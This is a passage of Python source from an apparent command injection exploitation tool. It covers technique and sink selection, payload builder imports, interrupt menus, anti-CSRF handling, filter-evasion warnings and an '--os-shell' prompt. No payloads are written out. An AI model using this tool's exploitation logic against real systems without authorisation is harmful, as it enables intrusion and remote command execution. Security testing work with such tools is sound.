    debug_msg = "Skipping the " + technique_label(injection_type, technique) + "."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

"""
Prompt the user to select a mobile User-Agent string.
"""
def mobile_user_agents():
  devices, default_index = common.load_mobile_user_agents()
  menu.mobile_user_agents(devices, default_index)

  while True:
    message = "Which smartphone do you want " + settings.APPLICATION + " to imitate through HTTP User-Agent header? "
    mobile_user_agent = common.read_input(message, default=str(default_index + 1), check_batch=True)
    try:
      choice = int(mobile_user_agent)
      if choice in range(1, len(devices) + 1):
        return devices[choice - 1][1]
      else:
        common.invalid_option(mobile_user_agent)
    except ValueError:
      if mobile_user_agent.lower() == "q":
        raise SystemExit()
      else:
        common.invalid_option(mobile_user_agent)


"""
Run host OS command(s) when injection point is found.
"""
def alert():
  if settings.ALERT:
    info_msg = "Executing alerting shell command(s) '" + str(menu.options.alert) + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    try:
      process = subprocess.Popen(menu.options.alert, shell=True)
      process.wait()
    except Exception:
      err_msg = "Error occurred while executing command(s) '" + str(menu.options.alert) + "'."
      settings.print_data_to_stdout(settings.print_error_msg(err_msg))

"""
Check for HTTP Method
"""
def check_http_method(url):
  if settings.CRAWLING and not settings.USER_DEFINED_POST_DATA:
    http_request_method = settings.HTTPMETHOD.GET
  elif menu.options.method:
    http_request_method = menu.options.method.upper()
  # A target that arrived carrying a method of its own - a request file, a proxy log, an operation a
  # specification describes - is asked the way it says to ask it. Worked out from whether it has a
  # body instead, every method that is neither GET nor POST would be sent as one of those two.
  elif settings.HTTP_METHOD:
    http_request_method = settings.HTTP_METHOD.upper()
  elif isinstance(url, str) and settings.INJECT_TAG in url:
    http_request_method = settings.HTTPMETHOD.GET
  else:
    if settings.COOKIE_INJECTION:
      http_request_method = settings.COOKIE
    elif settings.USER_DEFINED_POST_DATA:
      http_request_method = settings.HTTPMETHOD.POST
    else:
      http_request_method = settings.HTTPMETHOD.GET
  return http_request_method

"""
True (having said so) when Metasploit isn't installed - every msfvenom-backed payload needs it.
"""
def metasploit_missing():
  if os.path.exists(settings.METASPLOIT_PATH):
    return False
  settings.print_data_to_stdout(settings.print_error_msg(settings.METASPLOIT_ERROR_MSG))
  return True

"""
Suggest '--os-shell', unless it is already in play. Held back rather than printed here: it is
advice about the next run, so it belongs with the last lines of this one and not in the middle of
the output of whatever the finding is being used for.
"""
def suggest_os_shell():
  if not menu.options.os_shell:
    settings.OS_SHELL_SUGGESTION_PENDING = True

"""
Print the held-back '--os-shell' suggestion, once, wherever the run ends.
"""
def flush_os_shell_suggestion():
  if not settings.OS_SHELL_SUGGESTION_PENDING:
    return
  settings.OS_SHELL_SUGGESTION_PENDING = False
  info_msg = "Re-run with the '--os-shell' switch to access a command shell."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
What every target is owed once it is done with, whether or not the run ends here: the out-of-band
channel is closed and the file left for the command output is offered for deletion. Separate from
quit(), which always raises - so with several targets this never used to be reached at all.
"""
def finish_target():
  close_oob_channel()
  logs.write_results_rows()
  for cleanup_fn in list(settings.PENDING_FILE_CLEANUPS.values()):
    cleanup_fn()
  settings.PENDING_FILE_CLEANUPS.clear()
  remove_unconfirmed_files()
  logs.name_files_left_behind()
  # Said once at the end rather than per request: what was dropped is worth knowing, since results
  # are read from the requests that did answer.
  if settings.IGNORED_TIMEOUTS:
    info_msg = str(settings.IGNORED_TIMEOUTS) + " request"
    info_msg += "s"[settings.IGNORED_TIMEOUTS == 1:] + " timed out and "
    info_msg += ("were" if settings.IGNORED_TIMEOUTS != 1 else "was") + " skipped ('--ignore-timeouts')."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    settings.IGNORED_TIMEOUTS = 0
  if settings.UNDELIVERED_REQUESTS:
    info_msg = str(settings.UNDELIVERED_REQUESTS) + " request"
    info_msg += "s"[settings.UNDELIVERED_REQUESTS == 1:] + " could not be delivered to the target and "
    info_msg += ("were" if settings.UNDELIVERED_REQUESTS != 1 else "was") + " skipped."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    settings.UNDELIVERED_REQUESTS = 0

"""
Technique letters written out. Used to name what a run did not look at.
"""
def technique_names(letters):
  chosen = [settings.TECHNIQUE_LETTER_NAMES[_] for _ in settings.AVAILABLE_TECHNIQUES if _ in letters]
  if not chosen:
    return ""
  name = chosen[0] if len(chosen) == 1 else ", ".join(chosen[:-1]) + " and " + chosen[-1]
  return name + " technique" + "s"[len(chosen) == 1:]

# The techniques this run was told to leave out, named for the message that says so.
def untested_techniques():
  return technique_names([_ for _ in settings.AVAILABLE_TECHNIQUES if _ not in menu.options.tech])

"""
The payload builder the time-based technique uses: the same technique reaches either sink, and what
differs is only what the payload is written in - shell for a command, the language for an evaluation.
"""
def time_based_payloads():
  if menu.options.eval_sink:
    from src.core.eval.payloads import time_based as payloads
  else:
    from src.core.techniques.time_based import tb_payloads as payloads
  return payloads

"""
The payload builder the file-based technique uses, chosen the same way: the file it writes and reads
back is the technique's, and the sink only decides how the command that fills it is reached.
"""
def boolean_based_payloads():
  if menu.options.eval_sink:
    from src.core.eval.payloads import boolean_based as payloads
  else:
    from src.core.techniques.boolean_based import bb_payloads as payloads
  return payloads

"""
The payload builder the file-based technique uses, chosen the same way.
"""
def file_based_payloads():
  if menu.options.eval_sink:
    from src.core.eval.payloads import file_based as payloads
  else:
    from src.core.techniques.file_based import fb_payloads as payloads
  return payloads

"""
The payload builder the tempfile-based technique uses, chosen the same way: the file it writes and
then reads back a byte at a time is the technique's, and the sink only decides how the command that
fills it is reached, and in whose language the reading is asked for.
"""
def tempfile_based_payloads():
  if menu.options.eval_sink:
    from src.core.eval.payloads import tempfile_based as payloads
  else:
    from src.core.techniques.tempfile_based import tfb_payloads as payloads
  return payloads

"""
The prefixes an evaluation sink is reached through, the language's own execution functions included.

Built fresh every time rather than by rewriting the lists: this is asked for once per parameter, and
wrapping in place would wrap what the last parameter already wrapped.
"""
def eval_prefixes():
  prefixes = list(settings.EVAL_PREFIXES)
  for function in settings.EXECUTION_FUNCTIONS:
    # How a function is reached is the language's own spelling, not something to assume here.
    candidate = settings.EVAL_GRAMMAR.execution_prefix(function)
    if candidate not in prefixes:
      prefixes.append(candidate)
  return prefixes

"""
The boundaries a payload is wrapped in: what breaks into a shell command is not what breaks into a
string the target evaluates, so the sink chooses them rather than the technique.
"""
def sink_boundaries():
  if menu.options.eval_sink:
    return settings.EVAL_PREFIXES, settings.EVAL_SUFFIXES, settings.EVAL_SEPARATORS
  """
  A suffix whose whole job is to comment out what follows it is a suffix only where the shell has a
  comment to write. 'cmd.exe' has none that a trailing marker can use - 'REM' begins a statement
  rather than ending one - so a POSIX '#' asked of a Windows target is a boundary it cannot honour,
  sent once per separator on every parameter tested.
  """
  suffixes = settings.SUFFIXES
  if settings.TARGET_OS == settings.OS.WINDOWS:
    suffixes = [candidate for candidate in suffixes if candidate.strip() != settings.COMMENT]
  return settings.PREFIXES, suffixes, settings.SEPARATORS

"""
The boundaries that write the whole payload inside a substitution, for a value whose separators are only
text - within double quotes that cannot be closed, for one - where the shell still runs what '$( )' holds.
"""
def substitution_boundaries():
  if menu.options.eval_sink or menu.options.prefix or menu.options.suffix or settings.TARGET_OS == settings.OS.WINDOWS:
    return ()
  confirmed = settings.CONFIRMED_BOUNDARY.get(settings.CHECKING_PARAMETER)
  if confirmed and tuple(confirmed[:2]) not in settings.WRAPPERS:
    return ()
  return settings.WRAPPERS

"""
What the grammar in hand calls a separator, which is not what this target can chain on - the latter
is what 'chainable_separators()' narrows the list to, and a suffix is dead against a payload that
closed itself whether or not this target happens to chain on it.
"""
def grammar_separators():
  if menu.options.eval_sink:
    return settings.EVAL_SEPARATORS
  return settings.SEPARATORS

"""
Whether a technique is one this run is testing. Two separate choices sit behind it: which sink is
being tested, chosen with '--eval', and by which technique, chosen with '--technique'. A technique
runs when its letter was asked for and it reaches the sink in hand, so the two compose.

Out-of-band is not one of the techniques '--technique' names - its letter is not in
settings.AVAILABLE_TECHNIQUES, so a user can never ask for it there, and naming a technique
alongside '--oob' is refused rather than merged. The switch selects the out-of-band technique on
its own, which leaves it the only one this run is testing.
"""
def technique_selected(tech_letter, eval_sink=False):
  if tech_letter == settings.OOB_TECHNIQUE_LETTER:
    return bool(menu.options.oob)
  if bool(menu.options.eval_sink) != bool(eval_sink):
    return False
  return len(menu.options.tech) == 0 or tech_letter in menu.options.tech

"""
Whether this run is working through several targets rather than the one it was pointed at.

Wider than the flag a target list sets, because a crawl and a page of forms are the same thing
arrived at differently: the run was given somewhere to look rather than something to test, and what
it finds is a set of findings rather than one.
"""
def several_targets():
  return bool(settings.MULTI_TARGETS or settings.CRAWLING or menu.options.crawldepth or
              menu.options.forms or menu.options.sitemap_url or menu.options.bulkfile)

"""
Whether what was found on this target is to be acted on, or only reported.

Worth asking where there is another target waiting: a list is gone through to find out which of its
entries are vulnerable, and being dropped into a shell on the first one - or made to sit through an
enumeration of it - is not what that run was started for. A single target is what the run is about,
so nothing is asked there and the answer is yes.
"""
def exploit_this_target():
  if not several_targets() or not settings.CONFIRMED_INJECTION_POINTS:
    return True
  while True:
    message = "Do you want to exploit this injection point? [Y/n] "
    exploit = common.read_input(message, default="Y", check_batch=True)
    if exploit in settings.CHOICE_YES:
      return True
    elif exploit in settings.CHOICE_NO:
      return False
    elif exploit in settings.CHOICE_QUIT:
      raise SystemExit()
    else:
      common.invalid_option(exploit)
      pass

"""
Quit - hard_exit ends the process immediately (os._exit), otherwise SystemExit unwinds normally.
"""
def quit(filename, url, hard_exit):
  exploit = exploit_this_target()
  if settings.CONFIRMED_INJECTION_POINTS:
    confirmed_injection_points_summary()
    if exploit:
      suggest_os_shell()
    settings.CONFIRMED_INJECTION_POINTS = []
  # Post-detection actions run once, after detection finishes.
  if not exploit:
    settings.PENDING_POST_DETECTION_ACTIONS = []
    settings.PENDING_OS_SHELL_ENTRY = None
  else:
    # From here on the commands are the ones the user asked for.
    settings.EXPLOITATION_STARTED = True
  for action_fn in list(settings.PENDING_POST_DETECTION_ACTIONS):
    action_fn()
  settings.PENDING_POST_DETECTION_ACTIONS = []
  # Asked for with '--proof': run after everything the detection had to say, so the evidence stands
  # on its own rather than in the middle of the run's own reporting.
  from src.core.controller import proof
  proof.prove(filename, url)
  # Recurses into quit() when the shell exits; the rest runs there.
  if settings.PENDING_OS_SHELL_ENTRY:
    entry = settings.PENDING_OS_SHELL_ENTRY
    settings.PENDING_OS_SHELL_ENTRY = None
    entry()
  finish_target()
  if settings.LOAD_SESSION and not settings.LOGS_NOTIFICATION_SHOWN:
    settings.LOGS_NOTIFICATION_SHOWN = True
    logs.logs_notification(filename)
  logs.print_logs_notification(filename, url)
  common.show_http_error_codes()
  if hard_exit:
    raise exit()
  else:
    raise SystemExit()

"""
User aborted procedure
"""
def user_aborted(filename, url):
  settings.clear_current_line()
  save_cmd_history()
  abort_msg = "User aborted procedure "
  abort_msg += "during the " + assessment_phase()
  abort_msg += " phase (Ctrl-C pressed)."
  settings.print_data_to_stdout(settings.print_abort_msg(abort_msg))
  # Quit in the middle of a pass, before its re-ask.
  if settings.UNVERIFIED_PASS:
    forget_unverified_findings(*settings.UNVERIFIED_PASS)
    settings.UNVERIFIED_PASS = None
  if settings.LOAD_SESSION and not settings.LOGS_NOTIFICATION_SHOWN:
    settings.LOGS_NOTIFICATION_SHOWN = True
    logs.logs_notification(filename)
  run_pending_cleanups()
  logs.print_logs_notification(filename, url)
  common.show_http_error_codes()
  raise exit()

"""
Prompts for and applies a new verbosity level (0-4) - used by the Ctrl-C menus.
"""
def change_verbosity():
  msg = "Enter new verbosity level (0-4) [current: " + str(settings.VERBOSITY_LEVEL) + "] "
  # Ctrl-C is itself an explicit request for attention - always prompt for
  # real input here, even under --batch.
  choice = common.read_input(msg, default=str(settings.VERBOSITY_LEVEL), check_batch=False)
  try:
    level = int(choice or settings.VERBOSITY_LEVEL)
  except ValueError:
    level = None
  if level is not None and 0 <= level <= 4:
    settings.VERBOSITY_LEVEL = level
    menu.options.verbose = level
    info_msg = "Verbosity level set to " + str(level) + "."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  else:
    warn_msg = "Invalid verbosity level - keeping the current value (" + str(settings.VERBOSITY_LEVEL) + ")."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Ctrl-C during detection - ask how to proceed instead of aborting outright.
"""
def handle_detection_interrupt(filename, url):
  settings.clear_current_line()
  if settings.MULTI_TARGETS:
    msg = "How do you want to proceed? [(C)ontinue/ne(X)t target/(S)kip current technique/(e)nd detection phase/(n)ext parameter/(v)erbosity/(q)uit] "
    valid_choices = ("c", "x", "s", "e", "n", "v", "q")
  else:
    msg = "How do you want to proceed? [(C)ontinue/(S)kip current technique/(e)nd detection phase/(n)ext parameter/(v)erbosity/(q)uit] "
    valid_choices = ("c", "s", "e", "n", "v", "q")
  default = "C"
  choice = "q"
  try:
    while True:
      # Ctrl-C is itself an explicit request for attention - always prompt, even under --batch.
      choice = (common.read_input(msg, default=default, check_batch=False) or default).strip().lower()
      if choice in valid_choices:
        break
      common.invalid_option(choice)
  except KeyboardInterrupt:
    settings.clear_current_line()
    choice = "q"
  if choice == "c":
    raise settings.RetryTechniqueException()
  elif choice == "v":
    change_verbosity()
    raise settings.RetryTechniqueException()
  elif choice == "x":
    raise settings.NextTargetException()
  elif choice == "e":
    raise settings.EndDetectionPhaseException()
  elif choice == "n":
    raise settings.NextParameterException()
  elif choice == "q":
    user_aborted(filename, url)
  else:
    # "s" - move on to the next technique.
    raise settings.SkipTechniqueException()

"""
Ctrl-C outside the per-test loop (heuristics, WAF check, identification) -
too coarse to resume one specific test, so just offer to move on or quit.
"""
def handle_early_interrupt(filename, url):
  if not settings.MULTI_TARGETS:
    user_aborted(filename, url)
  settings.clear_current_line()
  msg = "How do you want to proceed? [ne(X)t target/(v)erbosity/(q)uit] "
  choice = "q"
  try:
    while True:
      # Ctrl-C is itself an explicit request for attention - always prompt, even under --batch.
      choice = (common.read_input(msg, default="X", check_batch=False) or "X").strip().lower()
      if choice in ("x", "v", "q"):
        break
      common.invalid_option(choice)
  except KeyboardInterrupt:
    settings.clear_current_line()
    choice = "q"
  if choice == "v":
    # No further prompting - changing verbosity just continues (next target).
    change_verbosity()
    return
  if choice == "q":
    user_aborted(filename, url)

"""
Ctrl-C during exploitation (shell, calibration, enumeration) - a vulnerability
is already confirmed, so the only real choice is whether to keep going.
"""
def handle_exploitation_interrupt(filename, url):
  settings.clear_current_line()
  # "v" here, not "c" - "C" is already taken by "Continue" in this menu.
  msg = "How do you want to proceed? [(C)ontinue/(v)erbosity/(q)uit] "
  choice = "q"
  try:
    while True:
      # Ctrl-C is itself an explicit request for attention - always prompt, even under --batch.
      choice = (common.read_input(msg, default="C", check_batch=False) or "C").strip().lower()
      if choice in ("c", "v", "q"):
        break
      common.invalid_option(choice)
  except KeyboardInterrupt:
    settings.clear_current_line()
    choice = "q"
  if choice == "v":
    # No further prompting - changing verbosity just continues.
    change_verbosity()
    return
  if choice == "q":
    user_aborted(filename, url)

"""
Connection exceptions
"""
def connection_exceptions(err_msg):
  # A request that cannot be encoded is not a connection that failed: every retry builds the same
  # one again, and the target never sees any of them.
  if "codec can't encode" in str(err_msg):
    error_msg = "Unable to build the request (" + str(err_msg) + "). An HTTP header carries only "
    error_msg += "the characters the protocol can encode, so a value given with any other is never sent."
    settings.print_data_to_stdout(settings.print_critical_msg(error_msg))
    raise SystemExit(settings.EXIT_FAILURE)
  # The attempt was counted when it was opened, so it is not counted again here.
  shown = settings.VISIBLE_CONNECTION_ERRORS
  requests.request_failed(err_msg)
  # Said, and waited for, only where the request is actually put again - and said once, not where the line above already did.
  if settings.MAX_RETRIES > 1 and stability.retries_left() and not stability.request_given_up():
    # A target that takes no connection is given its moment even while a delay is the measurement: one retried is measured again.
    delay = settings.DELAY_RETRY if stability.could_not_connect(err_msg) else stability.retry_delay_seconds()
    if delay:
      time.sleep(delay)
    if not any((settings.MULTI_TARGETS, settings.CRAWLING,settings.REVERSE_TCP,settings.BIND_TCP)) and settings.VISIBLE_CONNECTION_ERRORS == shown:
      warn_msg = "Connection error (" + str(getattr(err_msg, "reason", err_msg)) + "), retrying request (" + str(stability.attempts_made()) + "/" + str(stability.request_retries()) + ")."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
      settings.VISIBLE_CONNECTION_ERRORS += 1
  if not settings.VALID_URL :
    if stability.should_abandon_target():
      raise SystemExit()

"""
Tab Autocompleter
"""
def tab_autocompleter():
  try:
    # MacOSX tab compliter
    if 'libedit' in readline.__doc__:
      readline.parse_and_bind("bind ^I rl_complete")
    else:
      readline.parse_and_bind("tab: complete")
    readline.set_completer_delims(" \t\n")
    # Tab compliter
    readline.set_completer(menu.tab_completer)
  except (TypeError, AttributeError):
    error_msg = "Failed to initialize tab completion with the platform's readline library."
    settings.print_data_to_stdout(settings.print_error_msg(error_msg))

"""
Load commands from history.
"""
def load_cmd_history():
  if settings.READLINE_ERROR:
    return
  try:
    cli_history = settings.CLI_HISTORY
    # An empty file holds no history to load, and holds no header for the platform's own history
    # format either - so reading it fails where there was never anything to read.
    if os.path.isfile(cli_history) and os.path.getsize(cli_history):
      readline.read_history_file(cli_history)
  except (IOError, OSError, AttributeError, UnicodeError):
    if settings.VERBOSITY_LEVEL != 0:
      warn_msg = "There was a problem loading the history file '" + cli_history + "'."
      if settings.IS_WINDOWS:
        warn_msg += " See 'https://github.com/pyreadline/pyreadline/issues/30' for more info."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Save command history.
"""
def save_cmd_history():
  if settings.READLINE_ERROR:
    return
  cli_history = settings.CLI_HISTORY
  try:
    # Written whether or not the file is already there: writing it is what creates it - though the
    # directory it goes in is ours to make, and a run that ends early may not have needed it yet.
    if cli_history and readline.get_current_history_length():
      directory = os.path.dirname(cli_history)
      if directory and not os.path.isdir(directory):
        os.makedirs(directory, exist_ok=True)
      readline.set_history_length(settings.MAX_HISTORY_LENGTH)
      readline.write_history_file(cli_history)
  except (IOError, OSError, AttributeError):
    # Every path out of a run saves it, so the same failure would otherwise be reported twice.
    if settings.FAILED_HISTORY_FILE != cli_history:
      settings.FAILED_HISTORY_FILE = cli_history
      warn_msg = "Unable to write the history file '" + cli_history + "'."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Testing technique (title)
"""
def dashless_gap_note(technique):
  """
  What a run working a filtered '-' out of its payloads still cannot spell without one.

  'dashlesstest' reads 'test's comparisons, a word's length and a byte's ordinal without one, which
  between them are every '-' the results-, boolean-, time- and file-based techniques write. The
  tempfile-based one turns a whole file into the decimals of its bytes, and what performs that is
  asked for it through its options - spelled with the one character this target takes away, and
  with no other spelling of their own. Said here because a target that strips it answers such a
  payload exactly as it answers a parameter that was never injectable.
  """
  if settings.DASHLESS_TAMPER not in settings.MULTI_ENCODED_PAYLOAD:
    return
  """
  The same thing again, where the program is handed to an interpreter rather than to a shell.

  An alternative interpreter is given its statements through an option, and a payload that reaches
  for one carries that option whichever technique wrote it - so the script's own rewrites land on a
  payload the target was never going to run. The out-of-band transports feed theirs on standard
  input for exactly this reason; nothing here can, the program and the output word being handed over
  together, so it is said rather than left to read as a parameter that never answered.
  """
  if menu.options.interpreter and current_separator() not in ("|", "||"):
    warn_msg = "The '" + settings.DASHLESS_TAMPER + ".py' tamper script does not reach the '-' that "
    warn_msg += "'--interpreter' hands its program by, so a target that strips it answers these payloads as not injectable."
    settings.print_once(warn_msg)
  if technique != settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
    return
  warn_msg = "The '" + settings.DASHLESS_TAMPER + ".py' tamper script reaches every '-' this "
  warn_msg += "technique's comparisons are written with, but not the ones its byte reading needs, "
  warn_msg += "which are options and have no other spelling. A target that strips a '-' answers "
  warn_msg += "this technique as it answers a parameter that is not injectable."
  settings.print_once(warn_msg)

def testing_technique_title(injection_type, technique):
  # Said before the title, so what follows it is read knowing what this technique can still be
  # refused for - and once, which 'print_once' settles rather than the title's own repeats.
  dashless_gap_note(technique)
  # A new technique's title - the completion label below is free to print again for it.
  settings.LAST_COMPLETED_TECHNIQUE = None
  settings.LAST_DOT_BUCKET = -1
  technique = technique_label(injection_type, technique)
  announced = (settings.CHECKING_PARAMETER, technique)
  # Said again where something came between the title and the testing it announced - the questions
  # a file-based technique settles where it writes with, most of all. Asked of that interruption
  # rather than of the repeat alone: announced twice with nothing printed in between, there is no
  # break for the reader to continue from, and the title stays as it was.
  interrupted = settings.PROGRESS_INTERRUPTIONS != settings.LAST_ANNOUNCED_INTERRUPTIONS
  # Taken before the two are written back below, or it compares 'announced' against itself.
  same_line = settings.LAST_ANNOUNCED_TECHNIQUE == announced and not interrupted
  title = "Continue testing the " if (settings.LAST_ANNOUNCED_TECHNIQUE == announced and interrupted) else "Testing the "
  if settings.LAST_ANNOUNCED_TECHNIQUE != announced:
    settings.LAST_RESUMED_TECHNIQUE = None
  settings.LAST_ANNOUNCED_TECHNIQUE = announced
  settings.LAST_ANNOUNCED_REQUESTS = settings.TOTAL_OF_REQUESTS
  settings.LAST_ANNOUNCED_INTERRUPTIONS = settings.PROGRESS_INTERRUPTIONS
  if settings.VERBOSITY_LEVEL != 0:
    info_msg = title + technique + ". "
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  else:
    # Close a previous technique's dangling "... (done)" line first - unless this is the same line
    # about to be written again, which is overwritten in place rather than stacked underneath.
    if same_line:
      settings.redraw_current_line()
    else:
      settings.clear_current_line()
    info_msg = title + technique + ", please wait..."
    settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(info_msg))

"""
Injection progress - a "." as testing advances, " (done)" once the technique is finished.
"""
def injection_process(injection_type, technique, done=False, i=None, total=None):
  if settings.VERBOSITY_LEVEL != 0:
    return
  if not settings.PROGRESS_LINE_OPEN:
    announced = (settings.CHECKING_PARAMETER, technique_label(injection_type, technique))
    already_announced = settings.LAST_ANNOUNCED_TECHNIQUE == announced
    # The line only closed because something else legitimately printed over it (e.g. a Y/n prompt
    # deciding there is nothing left to try), not because testing moved on. Nothing is left to
    # close in that case: the technique was already announced, and that other output already
    # ended the line - neither re-announcing it nor a bare "(done)" with nothing before it on the
    # line says anything the user was not already told.
    """
    Nothing left to close, either because nothing happened since the title or because what did
    happen already printed itself out.

    A sweep that counted its boundaries off marked them on a line that something else then ended -
    the dots are behind it either way. Announcing the technique a second time to put "(done)" after
    it writes the title again with the three dots of "please wait..." and nothing of the work, so a
    sweep of a hundred questions is signed off looking like one that asked none.
    """
    if done and already_announced and (settings.TOTAL_OF_REQUESTS == settings.LAST_ANNOUNCED_REQUESTS
                                       or settings.LAST_DOT_BUCKET != -1):
      settings.LAST_COMPLETED_TECHNIQUE = technique
      return
    # Said a second time where something came between the title and the testing it announced, and
    # only a second time: a technique that stops to ask again, and again, would otherwise repeat
    # the line for every question. Until there is an ending to report, nothing more is said.
    if already_announced and settings.LAST_RESUMED_TECHNIQUE == announced and not done:
      return
    if already_announced:
      settings.LAST_RESUMED_TECHNIQUE = announced
    testing_technique_title(injection_type, technique)
  if done:
    # Can be hit once per false-positive retry on the same technique - only print once.
    if settings.LAST_COMPLETED_TECHNIQUE == technique:
      return
    settings.LAST_COMPLETED_TECHNIQUE = technique
    settings.print_data_to_stdout(" (done)")
    return
  # One dot per combination can get unreadably long - only cross a 4%-wide bucket.
  if total:
    bucket = int(((i * 100) / total) // 4)
    if bucket == settings.LAST_DOT_BUCKET:
      return
    settings.LAST_DOT_BUCKET = bucket
  settings.print_data_to_stdout(".")

"""
Check value inside boundaries.
"""
def value_inside_boundaries(parameter, http_request_method):
  # A regular expression is evaluated code, so only a code injection test asks about one.
  if not (menu.options.eval_sink or settings.EVAL_BASED_STATE):
    return parameter
  try:
    if isinstance(parameter, str):
      # Asked whether there are boundaries at all, rather than read off a match that may not be
      # there: a value carrying none raised on the spot, and the handler below took that for the
      # answer - which left it unable to tell a value with no boundaries from a fault in the
      # questions that follow, since both arrived here as the same silence.
      # Only a whole value written '/body/modifiers' is one; a path such as '/var/www/x' is not.
      ends = "|".join(re.escape(_) for _ in set([settings.URL_PARAM_DELIMITER, settings.POST_DATA_PARAM_DELIMITER, "&"]))
      bounded = re.search(r"=([\\/])(?:(?!" + ends + r").)+?\1[A-Za-z]*(?=" + ends + r"|\Z)", parameter)
      value_inside_boundaries = bounded.group() if bounded else None
      if value_inside_boundaries:
        pcre_mod_value = value_inside_boundaries + settings.PCRE_MODIFIER[1:2]
        if pcre_mod_value not in parameter:
          while True:
            message = "It appears that provided value '" + value_inside_boundaries + "' has boundaries."
            message += " Do you want to add the PCRE '" + settings.PCRE_MODIFIER + "'"
            message += " modifier outside boundaries? ('" + pcre_mod_value + "') [y/N] "
            modifier_check = common.read_input(message, default="N", check_batch=True)
            if modifier_check in settings.CHOICE_YES:
              parameter = parameter.replace(value_inside_boundaries, pcre_mod_value)
              value_inside_boundaries = pcre_mod_value
              break
            elif modifier_check in settings.CHOICE_NO:
              break
            elif modifier_check in settings.CHOICE_QUIT:
              raise SystemExit()
            else:
              common.invalid_option(modifier_check)
              pass

        inside = re.search(settings.VALUE_BOUNDARIES, value_inside_boundaries)
        value = inside.group(1) if inside else None
        if value:
          value = value_inside_boundaries.replace(value, value + settings.CUSTOM_INJECTION_MARKER_CHAR)
          while True:
            message = "Do you want to inject the provided value '" + value + "' inside boundaries?"
            message += " ('" + value + "') [y/N] "
            procced_option = common.read_input(message, default="N", check_batch=True)
            if procced_option in settings.CHOICE_YES:
              parameter = parameter.replace(value_inside_boundaries, value)
              break
            elif procced_option in settings.CHOICE_NO:
              break
            elif procced_option in settings.CHOICE_QUIT:
              raise SystemExit()
            else:
              common.invalid_option(procced_option)
              pass
  except Exception:
    pass

  return parameter

"""
Ignoring the anti-CSRF parameter(s).
"""
def explicitly_testable(parameter):
  # Asking for a parameter by name is asking for it to be tested, whatever it is called.
  name = parameter.split("=")[0].strip().lower()
  # A nested JSON field is asked for by its path, while the piece of the body holding it names its last key.
  return any(name == _.split("=")[0].strip().lower() or (name and _.strip().lower().endswith("." + name)) for _ in settings.TESTABLE_PARAMETERS_LIST)

"""
Settle what names the anti-CSRF token, from what the user wrote.

A name is taken as a name: where it would also read as an expression, the user is asked which was
meant, because the difference decides what the token is looked up by on every request from here on.
"""
def set_anticsrf_token(value):
  settings.CSRF_TOKEN_ORIGINAL = value
  try:
    re.compile(value)
    if re.escape(value) != value:
      message = "The provided value for the option '--csrf-token' ('" + value + "') is a regular expression? [y/N] "
      if common.read_input(message, default="N", check_batch=True) not in settings.CHOICE_YES:
        value = re.escape(value)
  except re.error:
    value = re.escape(value)
  settings.CSRF_TOKEN = value

"""
Offer to keep a parameter that looks like an anti-CSRF token up to date, where none was named.

The parameter is skipped for testing either way - what is asked here is whether its value should be
fetched again before every request, which is what a target that checks it requires.
"""
def offer_anticsrf_token(parameter):
  # Asked under '--batch' too, where its default leaves the token alone unless '--answers' says otherwise.
  if settings.CSRF_TOKEN or settings.LOAD_SESSION:
    return
  name = parameter.split("=")[0].strip()
  if not name or not any(name.lower().count(token) for token in settings.CSRF_TOKEN_PARAMETER_INFIXES):
    return
  message = "The parameter '" + name + "' appears to hold an anti-CSRF token. "
  message += "Do you want " + settings.APPLICATION + " to automatically update it in further requests? [y/N] "
  if common.read_input(message, default="N", check_batch=True) in settings.CHOICE_YES:
    set_anticsrf_token(name)

# Whether a parameter looks like an anti-CSRF token, which testing would only invalidate.
def ignore_anticsrf_parameter(parameter):
  # Split where the name ends rather than at every '=' it holds: a value carrying one of its
  # own - a token written in base64, most of them - is still that parameter's value, and a
  # parameter skipped without a word said is one nobody knows went untested.
  name, separator, value = parameter.partition("=")
  # The name is what names a token, the way 'offer_anticsrf_token' reads it: a value that merely
  # holds the word is ordinary input, and testing it is the whole point of being given it.
  if any(name.lower().count(token) for token in settings.CSRF_TOKEN_PARAMETER_INFIXES):
    if not explicitly_testable(parameter):
      offer_anticsrf_token(parameter)
      if separator:
        info_msg = "Ignoring the parameter '" + name
        info_msg += "' that appears to hold anti-CSRF token '" + value +  "'."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
      return True

# Whether a parameter is one '--randomize' carries a fresh value in, which is what it is for -
# a payload of ours in its place would be rewritten by the next request.
def ignore_randomized_parameter(parameter):
  name = parameter.split("=")[0].strip()
  if name in settings.RANDOMIZE_PARAMETERS_LIST:
    info_msg = "Skipping the randomized parameter '" + name + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    return True

"""
Ignoring the parameter(s) carrying session or framework state.
"""
def ignore_stateful_parameter(parameter):
  name = parameter.split("=")[0].strip()
  if name.upper() in settings.IGNORE_PARAMETERS and not explicitly_testable(parameter):
    info_msg = "Ignoring the parameter '" + name + "' that appears to hold session or framework state."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    return True

"""
Adapt newline characters in the payload depending on injection settings and OS.
"""
def sanitize_payload_newlines(payload):
  if (
    settings.USER_AGENT_INJECTION
    or settings.REFERER_INJECTION
    or settings.HOST_INJECTION
    or settings.CUSTOM_HEADER_INJECTION
  ):
    return payload.replace(settings.END_LINE.LF, ";")

  """
  Nothing else is rewritten.

  A newline inside a payload is written as the character it is meant to be - an interpreter's own
  line break is a carriage return where it is one - so there is nothing left here to correct, and a
  separator that is itself a newline must not be turned into something else.
  """
  return payload

"""
Normalize newline sequences (CRLF, CR, LF) into lowercase URL-encoded form.
"""
def normalize_newlines(payload):
  """
  A header value cannot carry a line break - one would end the header, or be refused outright - so
  any that the payload holds are written out in their encoded form instead.

  Only those. The payload used to be decoded whole first, which was needed while it arrived
